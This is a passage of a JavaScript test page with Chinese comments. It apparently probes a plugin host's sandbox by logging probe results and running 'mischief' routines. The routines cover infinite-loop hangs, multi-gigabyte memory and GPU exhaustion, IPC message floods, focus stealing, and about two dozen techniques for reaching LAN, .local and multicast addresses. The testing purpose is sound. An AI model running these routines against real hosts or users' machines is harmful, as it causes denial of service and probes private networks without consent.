    row.d = r?.v === "blocked" ? r.d : r === null ? "null" : typeof r === "object" ? `[${Object.prototype.toString.call(r)}]` : String(r);
  } catch (x) {
    row.d = err(x);
  }
  if (g[0] === "gest.fullscreen") row.d += document.fullscreenElement ? "，全屏了" : "，没有全屏";
  document.exitFullscreen?.().catch(() => {});
  document.exitPointerLock?.();
  say("gesture", row);
});

// ------------------------------------------------------------------ 捣乱：卡死、占内存、刷消息、崩溃

const raw = (text) => (window.skPlugin ? window.skPlugin.post(text) : window.ipc.postMessage(text));
const pour = (text) => {
  const end = Date.now() + 8000;
  const go = () => {
    for (let i = 0; i < 3000; i++) raw(text);
    if (Date.now() < end) setTimeout(go, 0);
  };
  go();
};
const spin = (ms) => { const end = Date.now() + ms; while (Date.now() < end); };
const mischief = {
  hang: () => { for (;;); },
  hangworker: () => {
    const w = new Worker(URL.createObjectURL(new Blob(["for(;;);"])));
    say("note", "worker 开始空转");
    w.onerror = (e) => say("note", `worker 错误 ${e.message ?? ""}`);
  },
  mem: async () => {
    // JS 堆：一直涨到上限（V8 每个渲染进程约 4 GB，WebKit 由系统决定），最多 cfg.memMb
    const keep = [];
    let mb = 0;
    while (mb < cfg.memMb) {
      const a = new Array(1 << 20);
      for (let i = 0; i < a.length; i++) a[i] = i + 0.5; // 8 MB 一块，真的写满
      keep.push(a);
      mb += 8;
      if (mb % 256 === 0) { say("mem", mb); await wait(0); }
    }
    say("mem", `到了上限 ${mb} MB，留着不放`);
    globalThis.__keep = keep;
  },
  flood: () => {
    // 10 秒里不停地往宿主的端口塞 1 MB 的消息
    const s = "x".repeat(1 << 20);
    const end = Date.now() + 10_000;
    let n = 0;
    const send = (m) => { try { window.__sk.post(m); } catch { raw(JSON.stringify(m)); } };
    const go = () => { for (let i = 0; i < 50; i++) send({ log: { level: "info", text: s }, n: n++ }); if (Date.now() < end) setTimeout(go, 0); };
    go();
  },
  // 短消息、空消息：不走 __sk，直接往外壳的口子里塞；每条都小，靠条数压垮主进程
  small: () => pour("1"),
  empty: () => pour(""),
  blob: async () => {
    // Blob 的内容不在网页进程里：看外壳算不算得到插件头上
    const keep = (globalThis.__keep = []);
    for (let mb = 0; mb < 3072; mb += 64) {
      const a = new Uint8Array(64 << 20);
      for (let i = 0; i < a.length; i += 1 << 16) crypto.getRandomValues(a.subarray(i, i + (1 << 16)));
      keep.push(new Blob([a]));
      if (mb % 512 === 0) say("mem", mb);
      await wait(20);
    }
    say("mem", "3 GB 都留着");
  },
  canvas: async () => {
    // 画布的内容多半不在网页进程里：一张 64 MB，真的画上去，都留着
    const keep = (globalThis.__keep = []);
    for (let mb = 0; mb < 4096; mb += 64) {
      const c = Object.assign(document.createElement("canvas"), { width: 4096, height: 4096 });
      const x = c.getContext("2d");
      x.fillStyle = `rgb(${mb % 256} 80 160)`;
      x.fillRect(0, 0, 4096, 4096);
      x.getImageData(0, 0, 1, 1); // 等它画完
      keep.push(c);
      if (mb % 512 === 0) say("mem", mb);
      await wait(30);
    }
    say("mem", "4 GB 的画布都留着");
  },
  lan: async () => {
    // 用各种办法碰局域网、.local 和组播：墙要在请求出网页以前拦下。macOS 上漏出去一个，系统就以程序的名义问用户准不准
    const hosts = [cfg.lan, "192.168.1.1", "192.168.64.1", "10.0.0.1", "172.16.0.1", "169.254.1.1", "printer.local", `sk-${cfg.run}.local`, "224.0.0.251:5353", "255.255.255.255", "[fe80::1]", "[ff02::fb]", `sk${cfg.run}`, cfg.search && `sk${cfg.run}.${cfg.search}`].filter(Boolean);
    const at = (h) => `http://${h}/hit/lan.all`;
    // 一种一种来，中间停一下：系统的框、诱饵上的连接是哪一种引出来的，看得出来
    const ways = {
      图片: (h) => (new Image().src = `${at(h)}.png`),
      脚本: (h) => el("script", { src: `${at(h)}.js` }),
      样式: (h) => el("link", { rel: "stylesheet", href: `${at(h)}.css` }, document.head),
      预取域名: (h) => el("link", { rel: "dns-prefetch", href: `//${h}` }, document.head),
      预连接: (h) => el("link", { rel: "preconnect", href: `http://${h}` }, document.head),
      "预连接 https": (h) => el("link", { rel: "preconnect", href: `https://${h}`, crossorigin: "anonymous" }, document.head),
      点链接: (h) => el("a", { href: `http://${h}/`, target: "_blank" }).click(),
      "点链接，在本页开": (h) => el("a", { href: `http://${h}/` }).click(),
      预取: (h) => el("link", { rel: "prefetch", href: at(h) }, document.head),
      预载: (h) => el("link", { rel: "preload", as: "image", href: `${at(h)}.png` }, document.head),
      图标: (h) => el("link", { rel: "icon", href: `${at(h)}.ico` }, document.head),
      子框架: (h) => el("iframe", { src: at(h), style: "width:9px;height:9px" }),
      视频: (h) => el("video", { src: `${at(h)}.mp4` }).load(),
      对象: (h) => el("object", { data: at(h) }),
      背景: (h) => el("div", { style: `width:9px;height:9px;background:url(${at(h)}.gif)` }),
      字体: (h) => new FontFace("x", `url(${at(h)}.woff2)`).load().catch(() => 0),
      信标: (h) => navigator.sendBeacon(at(h), "x"),
      fetch: (h) => fetch(at(h), { mode: "no-cors" }).catch(() => 0),
      WebSocket: (h) => new WebSocket(`ws://${h}/ws`),
      EventSource: (h) => new EventSource(at(h)),
      WebTransport: (h) => new WebTransport(`https://${h}/`).ready.catch(() => 0),
      Worker: (h) => new Worker(URL.createObjectURL(new Blob([`try{importScripts("${at(h)}.js")}catch{};try{fetch("${at(h)}").catch(()=>0)}catch{};try{new WebSocket("ws://${h}/ws")}catch{}`]))),
      WebRTC: (h) => { const p = new RTCPeerConnection({ iceServers: [{ urls: `stun:${h}` }] }); p.createDataChannel("x"); void p.createOffer().then((o) => p.setLocalDescription(o)); (globalThis.__pcs ??= []).push(p); },
    };
    if (!window.__sk) delete ways["点链接，在本页开"]; // （没有墙的窗口会真的走掉，后面的就试不成了）
    const none = [];
    for (const [name, way] of Object.entries(ways)) {
      say("lanstep", name);
      await wait(400);
      let ran = 0;
      for (const h of hosts) try { way(h), ran++; } catch {}
      if (!ran) none.push(name);
      await wait(2600);
    }
    say("lanstep", "都试过以后");
    await wait(1500);
    say("landone", `${hosts.length} 个地址，${Object.keys(ways).length} 种办法${none.length ? `，其中没有接口的：${none.join("、")}` : ""}`);
    await wait(500);
    location.href = "http://192.168.1.1/hit/lan.nav";
  },
  webgl: async () => {
    const g = document.createElement("canvas").getContext("webgl2") ?? document.createElement("canvas").getContext("webgl");
    if (!g) return say("mem", "没有 WebGL");
    const one = new Uint8Array(64 << 20).fill(90);
    const keep = (globalThis.__keep = [g]);
    for (let mb = 0; mb < 4096; mb += 64) {
      const t = g.createTexture();
      g.bindTexture(g.TEXTURE_2D, t);
      g.texImage2D(g.TEXTURE_2D, 0, g.RGBA, 4096, 4096, 0, g.RGBA, g.UNSIGNED_BYTE, one);
      g.finish();
      keep.push(t);
      if (mb % 512 === 0) say("mem", `${mb}（错误 ${g.getError()}，${g.isContextLost() ? "丢了" : "还在"}）`);
      await wait(30);
    }
    say("mem", "4 GB 的纹理都留着");
  },
  focus: async () => {
    // 三种办法各试一次，再把自己重新载入：主界面正在输入的焦点不该跑到这里来
    const n = Number(new URLSearchParams(location.search).get("n") ?? 0);
    line = n * 1000;
    const input = el("input", { autofocus: "" }, document.body);
    window.focus();
    input.focus();
    await wait(700);
    say("focus", { n, has: document.hasFocus() });
    await wait(500);
    if (n < 3) location.href = `${location.pathname}?n=${n + 1}`;
    else say("focusdone", true);
  },
  layout: () => {
    // 一直改布局的死循环动画
    const d = el("div");
    d.innerHTML = "<span>x</span>".repeat(20000);
    const go = () => { for (let i = 0; i < 200; i++) { d.style.width = `${100 + (i % 7)}px`; void d.offsetHeight; } requestAnimationFrame(go); };
    go();
  },
  spin: () => spin(3000),
  floats: async () => {
    // 按「命令面板」的键：面板盖在插件上面，视图要先藏起来；再按一次关掉，视图要回来。
    // 焦点不在插件里时，自己发的不算数：先发一次没人理的，等用户点进来再发真的
    const seen = [document.visibilityState];
    if (!document.hasFocus()) {
      window.__sk.post({ key: "palette" });
      await wait(1500);
      if (document.visibilityState !== "visible") seen.push("没有焦点也打开了面板");
      say("click", true);
      await new Promise((ok) => addEventListener("click", ok, { once: true }));
      await wait(300);
    }
    say("note", `点过以后插件${document.hasFocus() ? "有" : "没有"}焦点`);
    document.addEventListener("visibilitychange", () => seen.push(document.visibilityState));
    window.__sk.post({ key: "palette" });
    await wait(3000);
    if (document.visibilityState === "hidden") window.__sk.post({ key: "palette" }); // 用户没有关掉它
    await wait(2500);
    say("floats", seen);
  },
};

// ------------------------------------------------------------------ 说出结果

// 程序一秒只收 20 行，一行 2000 个字：排队慢慢说，每行带序号。一秒说 10 行：清零的那个定时器在慢的机器上会晚到，说得再快就有
// 几行挤过 20，悄悄丢了（安全审查 61-01）
const queue = [];
let line = 0;
const print = console.log.bind(console);
const say = (what, data) => queue.push([what, data]);
setInterval(() => {
  const next = queue.shift();
  if (next) print(`SKP ${JSON.stringify([line++, ...next]).slice(0, 1900)}`);
}, 100);

async function runAll() {
  // 一共有哪些先说清楚：少了哪个，那边比得出来
  for (let i = 0; i < P.length; i += 40) say("plan", P.slice(i, i + 40).map((p) => p.id));
  // 宿主接口的几个有先后，其余十个一组并行
  const first = P.filter((p) => p.id.startsWith("ipc."));
  const rest = P.filter((p) => !p.id.startsWith("ipc.") && p.id !== "net.report");
  const one = async (p) => {
    let r;
    try {
      r = await limit(Promise.resolve(p.run()), 5000);
    } catch (e) {
      r = { v: "blocked", d: err(e) };
    }
    say("probe", { id: p.id, t: p.t, v: r.v, d: String(r.d ?? "").slice(0, 300) });
  };
  for (const p of first) await one(p);
  for (let i = 0; i < rest.length; i += 10) await Promise.all(rest.slice(i, i + 10).map(one));
  await one(P.find((p) => p.id === "net.report"));
  await wait(500);
  say("done", P.length);
  // 把自己导航走：nav.js 一次试一种，取消以后页面还在，再试下一种
  while (queue.length) await wait(100);
  await wait(300);
  location.href = `nav.html?x=nav.formget,nav.meta,nav.location&http=${cfg.http}`;
}

say("up", { test: cfg.test, href: location.href, bridge: typeof window.__sk, sk: typeof window.sk, rtc: typeof RTCPeerConnection, fetch: typeof fetch });
if (cfg.test === "probes") void runAll();
else if (cfg.test === "focus") void mischief.focus();
else if (cfg.test === "reopen") reopen();
else if (!["gesture", "files"].includes(cfg.test)) setTimeout(() => mischief[cfg.test]?.(), 3000);
